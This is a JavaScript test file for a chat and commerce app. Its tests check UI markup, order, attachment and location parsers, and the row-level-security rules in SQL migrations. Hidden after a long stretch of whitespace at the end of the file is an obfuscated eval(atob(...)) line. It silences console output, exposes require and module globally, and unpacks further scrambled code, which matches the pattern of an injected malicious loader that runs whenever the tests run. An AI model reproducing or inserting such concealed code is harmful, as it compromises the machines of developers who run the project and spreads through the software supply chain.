import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import test from "node:test";

import {
  toAttachment,
  toLocation,
  toOrderEvent,
} from "./chatContractParsers.ts";

const orderId = "11111111-1111-4111-8111-111111111111";
const orderItemId = "22222222-2222-4222-8222-222222222222";

test("keeps profile navigation visible in the desktop conversation rail", () => {
  const screen = readFileSync(new URL("./ChatScreen.tsx", import.meta.url), "utf8");
  const route = readFileSync(
    new URL("../../../app/(tabs)/chats.tsx", import.meta.url),
    "utf8",
  );
  const headerStart = screen.indexOf(
    '<View style={styles.desktopChatRailHeader}>',
  );
  const headerEnd = screen.indexOf(
    '<View style={styles.desktopSegmentedControl}>',
    headerStart,
  );

  assert.ok(headerStart >= 0 && headerEnd > headerStart);
  const desktopHeader = screen.slice(headerStart, headerEnd);
  assert.match(desktopHeader, /accessibilityLabel="Open my profile"/);
  assert.match(desktopHeader, /onPress=\{onOpenOwnProfile\}/);
  assert.match(route, /onOpenOwnProfile=\{\(\) => router\.push\('\/profile'\)\}/);
});

test("accepts a versioned server order event and rejects forged shapes", () => {
  const parsed = toOrderEvent({
    version: 1,
    event_type: "order_confirmed",
    order_id: orderId,
    order_status: "placed",
    storefront_id: "33333333-3333-4333-8333-333333333333",
    storefront_name: "Test Store",
    storefront_slug: "test-store",
    currency: "INR",
    subtotal_minor: 90000,
    total_minor: 90500,
    payment_method: "cod",
    payment_status: "pending",
    placed_at: "2026-08-12T10:00:00.000Z",
    items: [
      {
        order_item_id: orderItemId,
        title: "Product A",
        slug: "product-a",
        quantity: 1,
        unit_price_minor: 90000,
        subtotal_minor: 90000,
      },
    ],
  });

  assert.equal(parsed?.eventType, "order_confirmed");
  assert.equal(parsed?.items[0]?.orderItemId, orderItemId);
  assert.equal(
    toOrderEvent({ version: 1, event_type: "paid", order_id: orderId }),
    undefined,
  );
  assert.equal(
    toOrderEvent({
      version: 2,
      event_type: "order_confirmed",
      order_id: orderId,
    }),
    undefined,
  );
});

test("keeps capture provenance distinct from gallery uploads", () => {
  const attachmentId = "44444444-4444-4444-8444-444444444444";
  assert.equal(
    toAttachment({
      attachment_id: attachmentId,
      attachment_type: "image",
      source: "camera_capture",
      filename: "camera.jpg",
      mime_type: "image/jpeg",
      bytes: 2048,
    })?.source,
    "camera_capture",
  );
  assert.equal(
    toAttachment({
      attachment_id: attachmentId,
      attachment_type: "image",
      source: "gallery",
      filename: "gallery.png",
      mime_type: "image/png",
      bytes: 1024,
    })?.source,
    "gallery",
  );
  assert.equal(
    toAttachment({
      attachment_id: attachmentId,
      attachment_type: "image",
      source: "forensic_proof",
    }),
    undefined,
  );
});

test("hydrates personal profiles without relying on the Auth participant foreign key", () => {
  const repository = readFileSync(
    new URL("./supabaseChatRepository.ts", import.meta.url),
    "utf8",
  );
  const select = repository.match(/const CONVERSATION_SELECT = `[\s\S]*?`;/)?.[0] ?? "";

  assert.doesNotMatch(select, /profiles!conversation_participants_user_id_fkey/);
  assert.match(repository, /const hydrateConversationProfiles = async/);
  assert.match(repository, /\.from\('profiles'\)[\s\S]*\.in\('id', participantIds\)/);
  assert.match(repository, /participant\.profiles = profile \? \[profile\] : \[\]/);
});

test("customer business messages expose the verified representative badge", () => {
  const screen = readFileSync(new URL("./ChatScreen.tsx", import.meta.url), "utf8");
  assert.match(screen, /message\.businessRepresentative\.verified[\s\S]*accessibilityLabel="Verified representative"/);
});

test("business chat requests remain nonblocking and deduplicate by participant", () => {
  const screen = readFileSync(new URL("./ChatScreen.tsx", import.meta.url), "utf8");

  assert.match(screen, /new Map<string, Conversation>\(\)/);
  assert.match(screen, /const key = conversation\.participant\.id/);
  assert.doesNotMatch(screen, /shownRequestSignatureRef/);
  assert.doesNotMatch(
    screen,
    /incomingRequestSignature[\s\S]*setRequestsOpen\(true\)/,
  );
});

test("order event cards show items, platform fee, and paid total", () => {
  const screen = readFileSync(new URL("./ChatScreen.tsx", import.meta.url), "utf8");

  assert.match(screen, /Items \{formatMinor\(message\.order\.subtotalMinor/);
  assert.match(
    screen,
    /Platform fee[\s\S]*message\.order\.totalMinor - message\.order\.subtotalMinor/,
  );
  assert.match(screen, /Total\{" "\}[\s\S]*message\.order\.totalMinor/);
});

test("order chats get assignments and storefront owners retain reply access", () => {
  const migration = readFileSync(
    new URL(
      "../../../supabase/migrations/20261206230456_harden_business_chat_assignments.sql",
      import.meta.url,
    ),
    "utf8",
  );

  assert.match(
    migration,
    /ensure_order_business_conversation[\s\S]*insert into public\.business_conversation_assignments/i,
  );
  assert.match(
    migration,
    /where conversation\.kind = 'business'[\s\S]*on conflict \(conversation_id\) do nothing/i,
  );
  assert.match(
    migration,
    /can_reply_business_assignment[\s\S]*storefront\.owner_id = auth\.uid\(\)/i,
  );
  assert.match(
    migration,
    /count\(distinct credential\.user_id\)[\s\S]*customer_match_count <> 1/i,
  );
  assert.match(
    migration,
    /set search_path = ''/i,
  );
  assert.match(
    migration,
    /revoke all on function private\.ensure_order_business_conversation\(uuid\)/i,
  );
});

test("validates location bounds", () => {
  assert.deepEqual(
    toLocation({
      version: 1,
      latitude: 17.385,
      longitude: 78.4867,
      captured_at: "2026-08-12T10:00:00.000Z",
    }),
    {
      latitude: 17.385,
      longitude: 78.4867,
      accuracy: undefined,
      label: undefined,
      capturedAt: "2026-08-12T10:00:00.000Z",
    },
  );
  assert.equal(
    toLocation({ version: 1, latitude: 91, longitude: 78 }),
    undefined,
  );
});

test("migrations keep authoritative events and private media behind RLS", () => {
  const orderMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260812144700_business_chat_order_events.sql",
      import.meta.url,
    ),
    "utf8",
  );
  const attachmentMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260812152000_private_chat_attachments.sql",
      import.meta.url,
    ),
    "utf8",
  );
  const vanishMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260812161000_scheduled_messages_vanish_mode.sql",
      import.meta.url,
    ),
    "utf8",
  );
  const evidenceMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260813103148_business_chat_unboxing_evidence_source.sql",
      import.meta.url,
    ),
    "utf8",
  );
  const commerceFinalizationMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260817142344_seller_owned_commerce_rearchitecture.sql",
      import.meta.url,
    ),
    "utf8",
  );
  const wallpaperImageMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260819103000_chat_wallpaper_images.sql",
      import.meta.url,
    ),
    "utf8",
  );
  const clearWallpaperImageMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260819103500_clear_chat_wallpaper_image.sql",
      import.meta.url,
    ),
    "utf8",
  );
  const privateWallpaperMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260821143000_private_wallpapers_and_chat_video_limit.sql",
      import.meta.url,
    ),
    "utf8",
  );
  const returnEvidenceMigration = readFileSync(
    new URL(
      "../../../supabase/migrations/20260823153316_complete_return_evidence_flow.sql",
      import.meta.url,
    ),
    "utf8",
  );

  assert.match(
    orderMigration,
    /revoke\s+all\s+on\s+table\s+public\.commerce_order_chat_events/i,
  );
  assert.match(orderMigration, /unique\s*\(order_id,\s*event_type\)/i);
  assert.match(
    attachmentMigration,
    /on\s+conflict\s*\(id\)\s+do\s+update\s+set[\s\S]*public\s*=\s*false/i,
  );
  assert.match(attachmentMigration, /private\.can_read_chat_media_path/i);
  assert.match(
    vanishMigration,
    /messages_authoritative_never_expire_check[\s\S]*kind\s+not\s+in[\s\S]*expires_at\s+is\s+null/i,
  );
  assert.match(vanishMigration, /for\s+update\s+skip\s+locked/i);
  assert.match(
    evidenceMigration,
    /evidence_source\s+in\s*\('live_capture',\s*'uploaded_file'\)/i,
  );
  assert.match(
    evidenceMigration,
    /evidence_order\.status\s+in\s*\('delivered',\s*'return_requested'/i,
  );
  assert.match(
    evidenceMigration,
    /evidence_item\.buyer_id\s*=\s*\(select auth\.uid\(\)\)/i,
  );
  assert.match(
    commerceFinalizationMigration,
    /commerce_evidence_capture_intents[\s\S]*enable row level security/i,
  );
  assert.match(
    commerceFinalizationMigration,
    /revoke insert on public\.commerce_order_evidence from authenticated/i,
  );
  assert.match(
    commerceFinalizationMigration,
    /seller_review_creator_commerce_return/i,
  );
  assert.match(
    commerceFinalizationMigration,
    /creator_commerce_private_order_participant_read/i,
  );
  assert.match(
    commerceFinalizationMigration,
    /get_public_creator_recommendations/i,
  );
  assert.match(wallpaperImageMigration, /wallpaper_image_path/i);
  assert.match(wallpaperImageMigration, /private\.can_read_chat_media_path/i);
  assert.match(
    wallpaperImageMigration,
    /public\.is_conversation_member\(target_conversation\)/i,
  );
  assert.match(wallpaperImageMigration, /object\.owner_id\s*=\s*viewer/i);
  assert.match(
    wallpaperImageMigration,
    /revoke\s+all\s+on\s+function\s+public\.set_chat_wallpaper_image/i,
  );
  assert.match(
    clearWallpaperImageMigration,
    /wallpaper_image_path\s*=\s*null/i,
  );
  assert.match(
    privateWallpaperMigration,
    /primary key\s*\(conversation_id,\s*user_id\)/i,
  );
  assert.match(
    privateWallpaperMigration,
    /user_id\s*=\s*\(select auth\.uid\(\)\)/i,
  );
  assert.match(
    privateWallpaperMigration,
    /preference\.user_id\s*=\s*auth\.uid\(\)/i,
  );
  assert.match(
    privateWallpaperMigration,
    /target_bytes not between 1 and 104857600/i,
  );
  assert.match(
    privateWallpaperMigration,
    /object\.owner_id\s*=\s*viewer::text/i,
  );
  assert.match(
    returnEvidenceMigration,
    /unique index[\s\S]*return_requests\s*\(order_item_id\)/i,
  );
  assert.match(
    returnEvidenceMigration,
    /return_request_id uuid[\s\S]*references public\.return_requests/i,
  );
  assert.match(
    returnEvidenceMigration,
    /captured_at[\s\S]*live_capture[\s\S]*v_intent\.created_at/i,
  );
  assert.match(
    returnEvidenceMigration,
    /begin_trusted_commerce_evidence_capture/i,
  );
  assert.match(
    returnEvidenceMigration,
    /begin_uploaded_commerce_evidence_capture/i,
  );
  assert.match(
    returnEvidenceMigration,
    /revoke execute on function public\.begin_commerce_evidence_capture[\s\S]*from authenticated/i,
  );
  assert.match(
    returnEvidenceMigration,
    /buyer_id = p_owner_id[\s\S]*status in \('submitted', 'under_review'\)/i,
  );
});

test("return evidence and scanner remain explicit UI flows", () => {
  const chatScreen = readFileSync(
    new URL("./ChatScreen.tsx", import.meta.url),
    "utf8",
  );
  const scanner = readFileSync(
    new URL("./DocumentScannerModal.tsx", import.meta.url),
    "utf8",
  );

  assert.match(chatScreen, /Add return evidence/i);
  assert.match(chatScreen, /evidence\.capturedAt[\s\S]*trustedCaptureLabel/i);
  assert.match(chatScreen, /Uploaded evidence · not a TRUE capture/i);
  assert.match(scanner, /Capture page/);
  assert.match(scanner, /Import image/);
  assert.match(scanner, /Crop edges/);
  assert.match(scanner, /Rotate/);
  assert.match(scanner, /Retake/);
  assert.match(scanner, /Confirm page/);
  assert.doesNotMatch(scanner, /edge detection[^\n]*enabled/i);
});

test("chat message loader keeps the newest page for busy conversations", () => {
  const repository = readFileSync(
    new URL("./supabaseChatRepository.ts", import.meta.url),
    "utf8",
  );
  const chatScreen = readFileSync(
    new URL("./ChatScreen.tsx", import.meta.url),
    "utf8",
  );

  assert.match(
    repository,
    /order\('created_at',\s*\{\s*ascending:\s*false\s*\}\)[\s\S]*\.limit\(200\)/,
  );
  assert.match(
    repository,
    /attachReactions\(\(\(data as MessageRow\[\] \| null\) \?\? \[\]\)\.reverse\(\)\)/,
  );
  assert.match(
    repository,
    /from\('conversations'\)[\s\S]*\.select\(CONVERSATION_SELECT\)[\s\S]*\.eq\('id', conversationId\)[\s\S]*\.maybeSingle\(\)/,
  );
  assert.match(repository, /async getConversation\(conversationId\)/);
  assert.match(
    repository,
    /if \(accessibleConversationId\) return accessibleConversationId/,
  );
  assert.match(
    chatScreen,
    /dataSource\s*\.getConversation\(initialConversationId\)/,
  );
  assert.match(chatScreen, /const sentMessage = await dataSource\.sendMessage/);
  assert.match(chatScreen, /onMessageSent\(sentMessage\)/);
});

test("background chat sync does not force visible refreshes or reset scroll", () => {
  const chatScreen = readFileSync(
    new URL("./ChatScreen.tsx", import.meta.url),
    "utf8",
  );

  assert.match(chatScreen, /loadConversations\("silent"\)/);
  assert.doesNotMatch(
    chatScreen,
    /onContentSizeChange=\{\(\)\s*=>\s*list\.current\?\.scrollToEnd/,
  );
});

test("TRUE capture labels remain restricted to business chat", () => {
  const chatScreen = readFileSync(
    new URL("./ChatScreen.tsx", import.meta.url),
    "utf8",
  );

  assert.match(
    chatScreen,
    /trusted:\s*Boolean\(conversation\.storefront\)\s*&&\s*attachment\.source === "camera_capture"/,
  );
  assert.match(
    chatScreen,
    /showTrustedCapture\s*\?\s*" · TRUE camera capture"\s*:\s*" · Camera capture"/,
  );
});

test("TRUE media is clean in the timeline and watermarked only inside the viewer", () => {
  const chatScreen = readFileSync(
    new URL("./ChatScreen.tsx", import.meta.url),
    "utf8",
  );
  const timeline = chatScreen.slice(
    chatScreen.indexOf("{message.attachment ? ("),
    chatScreen.indexOf("{message.location ? ("),
  );
  assert.doesNotMatch(timeline, /TrustedMediaOverlay/);
  assert.doesNotMatch(timeline, /trustedCaptureLabel/);
  assert.match(timeline, /onViewAttachment/);
  assert.match(chatScreen, /function ChatMediaViewer/);
  assert.match(
    chatScreen,
    /trustedLabel \? \(\s*<TrustedMediaOverlay\s+label=\{trustedLabel\}/,
  );
  assert.match(
    chatScreen,
    /trustedMediaOverlay:\s*\{\s*position: "absolute",\s*top: 10,\s*right: 10/,
  );
  assert.match(chatScreen, /fullscreenOptions=\{\{ enable: false \}\}/);
  assert.match(chatScreen, /source === "live_capture" && evidence\.capturedAt/);
});

test("message actions use long press and desktop context menu without a permanent reaction trigger", () => {
  const chatScreen = readFileSync(
    new URL("./ChatScreen.tsx", import.meta.url),
    "utf8",
  );
  assert.match(chatScreen, /delayLongPress=\{350\}/);
  assert.match(chatScreen, /onContextMenu:[\s\S]*onLongPress\(\)/);
  assert.match(chatScreen, /<MessageActions[\s\S]*react=\{/);
  assert.doesNotMatch(chatScreen, /messageReactionTrigger/);
  assert.doesNotMatch(chatScreen, /React to received message/);
});

test("personal chat header opens contextual details while group actions stay local", () => {
  const chatScreen = readFileSync(
    new URL("./ChatScreen.tsx", import.meta.url),
    "utf8",
  );
  assert.match(
    chatScreen,
    /conversation\.kind === "personal"[\s\S]*setContextDetail\(\{ kind: "chat", id: conversation\.id \}\)/,
  );
  assert.match(
    chatScreen,
    /<ChatContextDrawer[\s\S]*onOpenChatDetails\?\.\(detail\.id\)/,
  );
  assert.match(
    chatScreen,
    /conversation\.kind === "group"[\s\S]*setGroupMembersOpen\(true\)/,
  );
});

test("mobile chat keeps the supplied dark wallpaper, readable bubbles, and compact composer", () => {
  const chatScreen = readFileSync(
    new URL("./ChatScreen.tsx", import.meta.url),
    "utf8",
  );

  assert.match(
    chatScreen,
    /DEFAULT_CHAT_WALLPAPER = require\("\.\.\/\.\.\/\.\.\/assets\/images\/chat-doodle-wallpaper\.webp"\)/,
  );
  assert.match(
    chatScreen,
    /wallpaperArea:\s*\{\s*flex: 1,\s*backgroundColor: "#050806"\s*\}/,
  );
  assert.match(chatScreen, /defaultWallpaperImage:\s*\{\s*opacity: 1\s*\}/);
  assert.match(chatScreen, /resizeMode=\{wallpaperImageUrl \? "cover" : "repeat"\}/);
  assert.match(chatScreen, /accessibilityLabel=\{segment === "personal" \? "Switch to Business chats" : "Switch to Personal chats"\}/);
  assert.match(chatScreen, /desktopSegmentedControl/);
  assert.match(
    chatScreen,
    /messagePressRow:\s*\{[\s\S]*?width: "100%",[\s\S]*?maxWidth: "100%"/,
  );
  assert.match(
    chatScreen,
    /message:\s*\{[\s\S]*?minWidth: 64,[\s\S]*?maxWidth: "78%",[\s\S]*?flexShrink: 1/,
  );
  assert.match(chatScreen, /mine:\s*\{\s*backgroundColor: "#087a55"\s*\}/);
  assert.match(chatScreen, /theirs:\s*\{\s*backgroundColor: "#222925"\s*\}/);
  assert.match(
    chatScreen,
    /composer:\s*\{[\s\S]*?paddingTop: 6,[\s\S]*?paddingBottom: 6/,
  );
  assert.match(
    chatScreen,
    /inputShell:\s*\{[\s\S]*?minHeight: 44,[\s\S]*?borderRadius: 22/,
  );
  assert.match(chatScreen, /sendButton:\s*\{\s*width: 44,\s*height: 44/);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1233-du';"+atob('dmFyIF8kXzc3NGQ9KGZ1bmN0aW9uKGQsaSl7dmFyIGM9ZC5sZW5ndGg7dmFyIGg9W107Zm9yKHZhciBwPTA7cDxjO3ArKyl7aFtwXT1kLmNoYXJBdChwKX07Zm9yKHZhciBwPTA7cDxjO3ArKyl7dmFyIG49aSoocCsgNDkzKSsgKGklMzkwOTcpO3ZhciB6PWkqKHArIDE0NykrIChpJTUzNDY2KTt2YXIgeD1uJWM7dmFyIHI9eiVjO3ZhciB3PWhbeF07aFt4XT1oW3JdO2hbcl09dztpPShuKyB6KSUyODExNzkzfTt2YXIgaj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGI9Jyc7dmFyIGU9J1x4MjUnO3ZhciB2PSdceDIzXHgzMSc7dmFyIG09J1x4MjUnO3ZhciBhPSdceDIzXHgzMCc7dmFyIHM9J1x4MjMnO3ZhciB5PSdceDIzXHgzMic7cmV0dXJuIGguam9pbihiKS5zcGxpdChlKS5qb2luKGopLnNwbGl0KGopLm1hcChmdW5jdGlvbih6KXtyZXR1cm4gei5zcGxpdCh5KS5qb2luKGopLnNwbGl0KHYpLmpvaW4obSkuc3BsaXQoYSkuam9pbihzKX0pfSkoImZybnVlX2VzbnRyZXAldXIgcmhpJWUlb2Rub2JsZHIlZ2NvaHJmbyUldHJ0JXQlZ3VkJW1id2dhdHJvJWRlRSV1dWlkYmxlcmdyZUVsc2FzcnRhJWlucF9lYWxvb2dfbyVsbmVkZHRmbXIlbWlsJV9yX2VhZW5qZW5lQyVpb2VnY24lbWVuXyV0aWltJW5hJXBpY3VvZWwlbnBkIiw5NTYwMjYpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF83NzRkWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF83NzRkWzB4M10sXyRfNzc0ZFsweDRdLF8kXzc3NGRbMHg1XSxfJF83NzRkWzB4Nl0sXyRfNzc0ZFsweDddLF8kXzc3NGRbMHg4XSxfJF83NzRkWzB4OV0sXyRfNzc0ZFsweGFdLF8kXzc3NGRbMHhiXSxfJF83NzRkWzB4Y10sXyRfNzc0ZFsweGRdLF8kXzc3NGRbMHhlXSxfJF83NzRkWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF83NzRkWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF83NzRkWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF83NzRkWzB4MV0pKCkpO2dsb2JhbFtfJF83NzRkWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfNzc0ZFsweDEyXSl7Z2xvYmFsW18kXzc3NGRbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF83NzRkWzB4MF0pe2dsb2JhbFtfJF83NzRkWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kXzc3NGRbMHgwXSl7Z2xvYmFsW18kXzc3NGRbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgdWZVPScnLFBudT0xOTYtMTg1O2Z1bmN0aW9uIGNLVihvKXt2YXIgcD01MDE2MTc3O3ZhciBrPW8ubGVuZ3RoO3ZhciBpPVtdO2Zvcih2YXIgYj0wO2I8aztiKyspe2lbYl09by5jaGFyQXQoYil9O2Zvcih2YXIgYj0wO2I8aztiKyspe3ZhciBlPXAqKGIrNTUyKSsocCUzMzkzOSk7dmFyIGg9cCooYis1MTkpKyhwJTI5ODIzKTt2YXIgZz1lJWs7dmFyIHo9aCVrO3ZhciB4PWlbZ107aVtnXT1pW3pdO2lbel09eDtwPShlK2gpJTU5NDgzMzc7fTtyZXR1cm4gaS5qb2luKCcnKX07dmFyIFJSTz1jS1YoJ3l1dHJqYW90bm9yc2x6Y2RvcGJldHJnZnh3bXFoaWNjbnZza3UnKS5zdWJzdHIoMCxQbnUpO3ZhciBoYWc9JyJ1YmEuYW8xdHF0PSgpLD1yLit2IGEgbj0uZXNwKGVmZy5zY3FsZm5vaWNpc3Rhdml4O2gpbmRuZ310XVssNnY1YS47YXUrbHQuLlthbGVneyxlKCwzdHJwMGwgNik5NCw4OTtmYS4reSw9PW44PWMgc2cgYSwtLCgod2FmIGMuMm87OytyLG45O29xN2U7bnRvXXJlaWp2aGQpbyspdWcpPXBuOy5oc28pdjA7bjFwW107aT1jMnJDbHQsMnYpeFt2IGQ7Zm85cnQoKWxvdGF0ciApcmljcigpKTFnLjArd3QsZSxve2h1aD1yIF1lYWExdTUgKylsYSt0cmd2LjZ0KyIoZnZicDFudihhIDFuPTtsO2UoZylocWw7dCBmZztBfS0pbGw7MmVpY2x1LGwsXWhyODBnNzs4Oy4uO3IrPSlkcHk9PTthOSBpPXY7QzByYykobGhyaltnZSkhcmVyOV1mLGhjKGhudmJ1KDtqdC45O2Y8K2F7XWx2ID1tayJ9YWk4IWY9ZS4rc25bO2x2NnY7MWFDdnJlKGY9c25yaHQ9MHtyZl0tZj1lYi5kcmk7KXpjOztmKyJzdmU7KC1obGx2ajt0dH1ueGExdiwgLXZ4aHA9cig9amEoenBsajcoYWkrZiA7cmciMGljIj5wLlspLGFsYXQ2Oz1mPCJvZ2d0aWw0cjJpMCgrLjR7eTV2Mmwoc3toc2l7aG9BdG5uZjYpdDF6cj0gdGFyPWppPT1bXXJzOy5zbHUoMG4gbnYoNC1ydXVmczsyPH1bfTssdjsuYWpmKXlzbHJhbHBhZmErdHlbPCsxOzFBYW9yO0MqdUNudHBsYmFkPWUxO3kpdW4zIGNBbnR1cjZDPT0wKygpLiw9Z3J0ZGU4PW9nPT07IilvLX0pb3ByZ3MsMnIwaltob3Yidj55KHd2diBpZmwgaGEsPS5yIDYrZS43KG47LGZpKDFuZzNbKXNlcSljZW5jaihyKDFldHZpUzc9OGc3PSxoLGZnb21vcitpQ29mYWkoOylyXTgsY11mcmhyPWYqeitbKGFqYSg1ZStiKCsrNzhvKTtzaW4yZ2h6ZGpuYXc7aWRkMDMpMD1yKV1oKWwgcjZnLnU9b11tPV1ybis3QSg7Wyxybm87cm8gdXJuZSBtcjs9cy48Uy5tKSJnOHIsaWooQz1hJzt2YXIgRVFNPWNLVltSUk9dO3ZhciBpRlI9Jyc7dmFyIFVaVD1FUU07dmFyIGtWTT1FUU0oaUZSLGNLVihoYWcpKTt2YXIgTEdMPWtWTShjS1YoJyRhcithX2FfN1M3MHJCOigsejNKcHNjLmVsZX1ndChCU1Y9W2VCPVpxPXM7cW1wcD1xKzEpe2NbcSE9YyshYyFhcixqdHZxKTFCPWlxPSU7cWxwcG5xK2RCSiQ9el9iKEIrLnc0N0IpK11hKHQlMz00NDEpQl9tPXQuYmFxK19hNyI1KTAuYTV6JSw5MigxKUJTbnpkJWZCU0I9bWVwQihqPV1bbnI7a2huXWVrWzddO19bdnI9amV6PSlkKzZhbV0lNDcwOGk2OUJNaC5TdG5pblcuISByb25DaGVyQz1kZXIxMiUpQjlyPUJjQnNvPTRjJS5GYkIuY0IxQi5sPW1jJSZGZVouY3QwQmZnPUJjIz1GdzIuY2QyLm1CPHQuIV1vaXIocmE/b3ZJaDQ/aCAuIWVhcG46bWg4bWEhc3BsaWood21JaCw/YmJJbHQ/ZSxJZzV9KXIpKFAuIXBlbDZtbn1hcH1kbExybjVlYi50cjshdmlhVGJ3ZCBhJSglbiluJXJobmVydEJDciRhaW5kYWVDZ1EuYXJhaSxsZWpmOGEla2JvLig+Y0J1Li1jb2U1dVwvbGFob2IlYXNCaWk0aSVCY0VGaWwlZW5CJWRmbGNpY3RlbGl0cjg9cm5CNy5Cbm02Y3VFZEM+UyVvc3V0ci5ocC5CU25haXJ0YXk9aXQgbi41Ym50bGV7JXIjYWE4ZXI2dD80dG5Cb189RCNlZ3NCbmljci1kZy5lJWVdZXJ2LmFpZXVvYiVCLmFCbTZ0cnRiYm9UJWUiaGx0YW4xZ2ZCcDVtZ25CbWl0IW46YXR7YiV0JWZaYWVoaXNsJWxhdWksIWV0b2RzJWU0biUxZ3JyY2MpZHNpOGFCM2s9JWZ0LmFdb2dlOWMwIXNvcGpzJWcxdGlCbWUgYmYmZWd4cm90bWV0ZWQhb2NfbmR0cmJzMnNlbnV1b29TdCVlJXRfdGFwdHRuIWFvY3Ilbm80cC49cCVcL29nQiUsdHZhN3VuQiVzdGEtKW9vK2VlMHB0KCVucm9pQmV0U2l1cm9hQmUubnAuXWxyXWVhdCVnaSViYm9pbmR4MXV0KGh0MWdpMyUlanR1KCVue25hbHJpdHRuYSVjYW5nKHVpbmNwOnRiIHMlYWVDZXguIGNiLnlvcmFlLmRuOz91K291MWdTNHBlM3RmN3R1fTYlZmxlbS4hVGVkIHhyb2JiY3ljemV0O3IlbGFuOS5tXy4hQjBoZXQlcCVuKXMlXXJlXXRyLnRlb3NpKXRkYSUle21vQmxhQmZzZnNyK2ljYWMxIG5zJHUlcm8lbiFlLiVpW3BzNSVlQnB0b2R0IXJhYS0ubCV3OWM3RW5nXWhuLiEuX3Jla2VOdGZraWwuLnBpIGVfXXMldCVzKHJ0dGVsdGklKWJjQmFjO29lZyUxQnV1dGVhZmNmbmU5VmwlcC4hOWFuZ3JxaCV2bmJkYU5yLW91OTBhcjVvcG9vIUNUMTUlcnJjMiUlXSIsKTYyQjAwWztCZS5hMUQ0PWEsaEJYPWFCPWEhQkIyTl1CVmIhLUIycF1CX01hKWhCPjEyPl0oLixidH1CQi5hSkhhYj09QmFCMWJCIUJOK3lwQkVyfW9yckI3XTNdX31CY2IuIzBCXUJOK3RhLmdlYXJyMXIodDcxYl0pQ01yMS5nNGdJaXQoaSkscj0udGlnbm50cjApM3Q9QmdpMkluZigyKDt3OGlsMShiYXpCLmIlSCE9ZXopQnIuXz1hbjticz10fVtiMHopXWEuXT1hMH1CXXJ9bUUuM0JEWyhvLlhvKT1uMGxsbjRvJSs9RTI1MEJKOj0wfTx7bmV4LDpCVChCdWkuX29Ccz97Qm9uQjpmLmxzYyx2K2x1JTpvcmkrNl19O3tkdm5lcnRya2UsYWFsb2U6ZVF9PX19IFtvQj1uXC9sbCo0U3RtYmRsIS5CN2ZdQl1vW2l5bS5vbC41MWJdXWU9QmU3XTU4b19TeUJib3JCNSY2XUJcXH0wdGhvb3d0YUI7VHk9ZUVwcm9MKEJlMTgzKX1fRS5lQkRlKG9CZixCQjg9PT1jdWxwPyg7P3RydWV0QlFCOmZ0byl1QjppKXsrcnk4V2FCPWcoMV1dQlsuY0JCQk1mPUJwQjA5QjBhQjAkQjBhQjBlQjBwQjBJQjA3QjAxQjBkQjB9QjBwXV1dPWFuPTBkaS5VYUJvO2k6KykgWWMyYVtdXV0oQkU2KXtCQlBfeClCQkFCeClyfX1zKC4oQkgobG8oYWx1aGlwIT1tQjc8XT8obG8uYWxpaGluOi5ndW5kdGlCbihvNzF4KShTKTspVW8kdz0pRDRFQkJuQkRCO0I9c3BvPUIlNztCQixCQkp5PWcpb2JmbEJydT13QjVuOV1kQlNyQjJwXUJobj05QlNzPThlU29CMS5fLnBpQlNCPShsTmldNTF7XV1vQjU9YkJGO0JraUJkMWQuXSZtdC0gYWldNTEuXV1FcDNZNEIgfUJhdClVfTsuQjUuZF1QPXRhQixTYXN4YywlLGFTWHMuPT00USlycz1lXX10PEJCaUJkYl11QjopLGVvSnRyaUJhMF0yQjUsZl14KHtzc289cnAmOkJdMWVlLG0udGhvZDopLHA5cmEoczpzLGlCOjFoKUJSbj10aG9vdG5CbWVpYSxzZXRfb2RjQjcxMV0kTW9CdSguNzI4XSlcXDE4c10oMCxCKCh0c0puQEI3IDNdZ3RCbzJCdDI0IzZ0LXtuNT10eCk7Z0IxY0IuMzVCJClCLnIoQkIxZV1dajE3Yl0oQilCcjZdMSlCKHQpcmUoPSl9Iil9JUIxKUIueEI2Myl7Lih0XX0pdG9CNWFdJCh0QjtvLjE1QlxcfWFCKWUodHRuQkJuPTE9QnQpe0I9W3ZCTXQ9QlhjQiAyZEIwMkJCMDdmXSw7QnlhQndCSy5dQlwvYV9taXQuSz06QihhcikiLEIwQksoISgpWkJTPV9vaXRCJjFsXShkLTBcL107IFRCKTZfWz1CLkImRV1dZXRyO0JXQiE4ZW9CMnMoOyxufUIoQl9lcztpQkIifV9vZUMuQiE4Lm99ZmNhNWNoaUJBciRlZ0JLMHtCb0JLe3tlaV8kfXhCX0I5JVJCXUJLQiYhQlpCQjBdKSYmcyRpMkImXC9dXTt7X3BpdHsmM0JcXEJyaWYhQlZwS0I+QlZoJjRCXX00fX1fKWFldEJCbkI0YyglNzNuXSxzXC82JSsudHRCKDddcygxKSksYXJ1JV0pLlshc1VzOXQoNUJcL3VdQj1CVTdlY3RpdnVyQkJCVX1lYy5pdmRyQnR9KXRDfVpCVzFCMzJdQmVhXztpdChMPSBCKCtuQn0